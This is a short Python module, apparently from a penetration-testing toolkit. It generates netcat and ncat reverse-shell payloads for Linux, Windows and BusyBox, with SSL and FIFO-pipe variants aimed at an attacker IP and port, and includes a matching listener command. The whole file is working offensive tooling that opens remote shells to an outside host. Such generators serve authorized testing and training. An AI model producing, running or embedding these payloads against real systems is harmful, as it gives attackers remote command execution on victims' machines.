"""
Netcat / Ncat reverse shell generators.
Author: Muhammad Shaban
"""


def generate(ip: str, port: int) -> dict:
    """Generate netcat and ncat reverse shell variants.

    Covers:
      - Traditional nc with -e flag (Linux and Windows)
      - Nmap's ncat with -e flag (Linux and Windows)
      - ncat with SSL encryption
      - nc without -e flag using FIFO pipes
      - BusyBox variant using mknod

    Args:
        ip: Attacker IP address
        port: Listener port

    Returns:
        dict: Mapping of variant names to payload strings
    """
    return {
        "nc_e": f"nc -e /bin/sh {ip} {port}",
        "nc_e_windows": f"nc.exe -e cmd.exe {ip} {port}",
        "ncat_e": f"ncat -e /bin/sh {ip} {port}",
        "ncat_e_windows": f"ncat.exe -e cmd.exe {ip} {port}",
        "ncat_ssl": f"ncat --ssl -e /bin/sh {ip} {port}",
        "nc_no_e": (
            f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|"
            f"nc {ip} {port} >/tmp/f"
        ),
        "nc_no_e_busybox": (
            f"rm /tmp/f;mknod /tmp/f p;cat /tmp/f|/bin/sh -i 2>&1|"
            f"nc {ip} {port} >/tmp/f"
        ),
    }


def get_listener() -> str:
    """Get the listener command for netcat shells."""
    return "nc -lvnp {port}"